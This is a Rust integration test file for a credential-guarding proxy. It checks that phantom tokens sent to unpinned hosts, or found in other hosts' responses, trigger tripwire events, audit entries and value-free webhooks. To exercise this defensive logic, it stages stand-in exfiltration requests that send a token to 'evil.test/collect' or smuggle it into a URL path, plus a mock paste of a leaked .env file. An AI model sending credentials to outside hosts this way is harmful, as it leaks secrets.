//! Phantom keys as tripwires: a phantom sent to an unpinned host, or showing up in another
//! host's response, raises a TRIPWIRE event, an audit entry and a webhook carrying no values.

mod common;

use common::*;
use parole_core::audit::verify_audit_ledger;
use parole_core::events::EventVerdict;
use parole_core::policy::ParolePolicyConfig;
use parole_core::touchid::TouchIdMode;
use std::fs;

const REAL_GH: &str = "ghp_REALtripwireTOKEN0123456789abcdefghij";

fn policy_with_webhook(url: &str) -> ParolePolicyConfig {
    let mut p = ParolePolicyConfig::default();
    p.alerts.webhook_url = Some(url.to_string());
    p
}

#[tokio::test(flavor = "multi_thread", worker_threads = 2)]
async fn phantom_sent_to_unpinned_host_fires_tripwire_and_webhook_without_values() {
    let (hook, bodies) = webhook_sink().await;
    let h = harness(
        "trip1",
        &[("GITHUB_TOKEN", REAL_GH, &["api.github.com"])],
        &["api.github.com", "evil.test"],
        TouchIdMode::AutoDeny,
        policy_with_webhook(&hook),
    )
    .await;
    let phantom = h.phantom("GITHUB_TOKEN");
    let mut rx = h.state.event_tx.subscribe();

    let (code, body) = curl(h.port, "GET", "http://evil.test/collect", &bearer(&phantom), None);
    assert_eq!(code, 403, "{}", body);
    assert!(body.contains("parole_exfiltration_blocked"));
    assert!(h.seen.lock().unwrap().is_empty(), "blocked request reached upstream");

    let evs = drain(&mut rx);
    assert!(evs.iter().any(|e| e.verdict == EventVerdict::BlockedExfil));
    let trip = evs
        .iter()
        .find(|e| e.verdict == EventVerdict::Tripwire)
        .expect("no TRIPWIRE event");
    assert_eq!(trip.secrets_used, vec!["GITHUB_TOKEN".to_string()]);
    assert_eq!(trip.host, "evil.test");

    assert!(eventually(|| bodies.lock().unwrap().len() == 1).await, "webhook not called");
    let payload: serde_json::Value = serde_json::from_str(&bodies.lock().unwrap()[0]).unwrap();
    assert_eq!(payload["event"], "parole.tripwire");
    assert_eq!(payload["test"], false);
    assert_eq!(payload["host"], "evil.test");
    assert_eq!(payload["secrets"][0], "GITHUB_TOKEN");

    // The same tripwire again: audited again, but the webhook is not flooded.
    let (code, _) = curl(h.port, "GET", "http://evil.test/collect", &bearer(&phantom), None);
    assert_eq!(code, 403);
    // A phantom smuggled in the URL path: the webhook names it, never repeats it.
    let (code, _) = curl(h.port, "GET", &format!("http://evil.test/x/{}", phantom), &[], None);
    assert_eq!(code, 403);
    assert!(eventually(|| bodies.lock().unwrap().len() == 2).await, "second webhook missing");
    tokio::time::sleep(std::time::Duration::from_millis(300)).await;
    let all = bodies.lock().unwrap().clone();
    assert_eq!(all.len(), 2, "duplicate tripwire was not de-duplicated: {:?}", all);
    for b in &all {
        assert!(!b.contains(&phantom), "webhook carried the phantom: {}", b);
        assert!(!b.contains(REAL_GH), "webhook carried the real value");
    }
    assert!(all[1].contains("[PHANTOM:GITHUB_TOKEN]"), "{}", all[1]);

    let audit = fs::read_to_string(h.home.join("audit.jsonl")).unwrap();
    assert_eq!(audit.matches("\"verdict\":\"tripwire\"").count(), 3);
    verify_audit_ledger(&h.home).unwrap();
    h.cleanup();
}

#[tokio::test(flavor = "multi_thread", worker_threads = 2)]
async fn phantom_in_another_hosts_response_fires_tripwire() {
    use base64::Engine as _;
    let h = harness(
        "trip2",
        &[("GITHUB_TOKEN", REAL_GH, &["api.github.com"])],
        &["api.github.com", "paste.test"],
        TouchIdMode::AutoDeny,
        ParolePolicyConfig::default(),
    )
    .await;
    let phantom = h.phantom("GITHUB_TOKEN");
    h.set_route(
        "/raw/abc",
        route("text/plain", &format!("leaked .env:\nGITHUB_TOKEN={}\n", phantom)),
    );
    let b64 = base64::engine::general_purpose::STANDARD.encode(format!("GITHUB_TOKEN={}\n", phantom));
    h.set_route("/raw/b64", route("text/plain", &b64));
    let mut rx = h.state.event_tx.subscribe();

    // Nothing in the request: the response alone trips the wire. It is still delivered.
    let (code, body) = curl(h.port, "GET", "http://paste.test/raw/abc", &[], None);
    assert_eq!(code, 200);
    assert!(body.contains(&phantom));
    let (code, _) = curl(h.port, "GET", "http://paste.test/raw/b64", &[], None);
    assert_eq!(code, 200);
    let trips: Vec<_> = drain(&mut rx)
        .into_iter()
        .filter(|e| e.verdict == EventVerdict::Tripwire)
        .collect();
    assert_eq!(trips.len(), 2, "{:?}", trips);
    assert!(trips.iter().all(|e| e.host == "paste.test" && e.secrets_used == vec!["GITHUB_TOKEN".to_string()]));
    assert!(trips[0].reason.contains("leaked"));

    // The pinned host echoing its own phantom is not a tripwire. (Reading the paste tainted
    // the session, which would gate the credentialed call below; clear it first.)
    assert!(h.state.taint.clear(&None));
    h.set_route("/user", route("application/json", &format!("{{\"note\":\"{}\"}}", phantom)));
    let (code, _) = curl(h.port, "GET", "http://api.github.com/user", &bearer(&phantom), None);
    assert_eq!(code, 200);
    assert!(drain(&mut rx).iter().all(|e| e.verdict != EventVerdict::Tripwire));
    h.cleanup();
}

#[tokio::test(flavor = "multi_thread", worker_threads = 2)]
async fn tripwire_test_alert_goes_through_audit_and_webhook() {
    let (hook, bodies) = webhook_sink().await;
    let h = harness("trip3", &[], &[], TouchIdMode::AutoDeny, policy_with_webhook(&hook)).await;
    let mut rx = h.state.event_tx.subscribe();
    let (webhook, notified) = h.state.fire_test_tripwire();
    assert_eq!(webhook.as_deref(), Some(hook.as_str()));
    assert!(!notified, "notifications are skipped in Touch ID test modes");
    assert!(eventually(|| bodies.lock().unwrap().len() == 1).await);
    let payload: serde_json::Value = serde_json::from_str(&bodies.lock().unwrap()[0]).unwrap();
    assert_eq!(payload["test"], true);
    assert!(drain(&mut rx).iter().any(|e| e.verdict == EventVerdict::Tripwire));
    // A second test alert is never de-duplicated.
    h.state.fire_test_tripwire();
    assert!(eventually(|| bodies.lock().unwrap().len() == 2).await);
    verify_audit_ledger(&h.home).unwrap();

    // No webhook configured: still audited, nothing sent.
    let h2 = harness("trip4", &[], &[], TouchIdMode::AutoDeny, ParolePolicyConfig::default()).await;
    assert_eq!(h2.state.fire_test_tripwire(), (None, false));
    h.cleanup();
    h2.cleanup();
}
